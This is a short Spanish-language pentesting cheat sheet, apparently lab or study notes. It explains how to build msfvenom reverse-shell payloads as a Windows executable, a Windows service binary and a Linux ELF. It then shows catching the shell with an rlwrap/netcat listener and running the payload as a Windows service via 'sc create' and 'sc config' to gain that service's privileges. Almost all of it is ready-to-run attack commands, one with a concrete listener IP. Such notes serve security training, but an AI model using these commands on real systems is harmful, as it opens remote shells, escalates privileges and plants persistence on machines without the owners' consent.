# Msfvenom — payloads de reverse shell

Generación de payloads con msfvenom: ejecutable Windows, servicio y ELF.

## 3. Payloads con msfvenom

**Ejecutable Windows:**

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP_LOCAL> LPORT=<PUERTO> -f exe -o shell.exe
```

**Servicio Windows** (para servicios con rutas débiles):

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP_LOCAL> LPORT=<PUERTO> -f exe-service -o svc.exe
```

**Linux:**

```
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<IP_LOCAL> LPORT=<PUERTO> -f elf -o shell.elf
```

> Ojo con los errores tipeados del propio msfvenom: `invalid payload: windows/x64/sheel_reverse_tcp` significa que el nombre del payload está mal escrito (`sheel` → `shell`).

Generamos el payload (verso servicio) y escuchamos:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.66.101.33 LPORT=4444 -f exe-service -o svc.exe
```

```
rlwrap nc -lvnp 4444
```

## 6. Reverse shell como servicio (msfvenom)

Payload pensado para registrarse (o sustituir) un servicio, así que se ejecuta con la cuenta de ese servicio:

```
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP_LOCAL> LPORT=4444 -f exe-service -o svc.exe
```

- `-f exe-service` → el binario incluye la infraestructura de servicio (arranca/para con él). Si en vez de eso solo sobrescribimos el binario de un servicio existente, vale un exe normal (`-f exe`).

Escuchamos y lo lanzamos (por ejemplo cambiando el `binPath` de un servicio con `sc config`, sección anterior):

```
rlwrap nc -lvnp 4444
```

Si lo usamos como servicio nuevo:

```
sc create <servicio> binPath= "C:\ruta\svc.exe" start= auto
sc start <servicio>
```
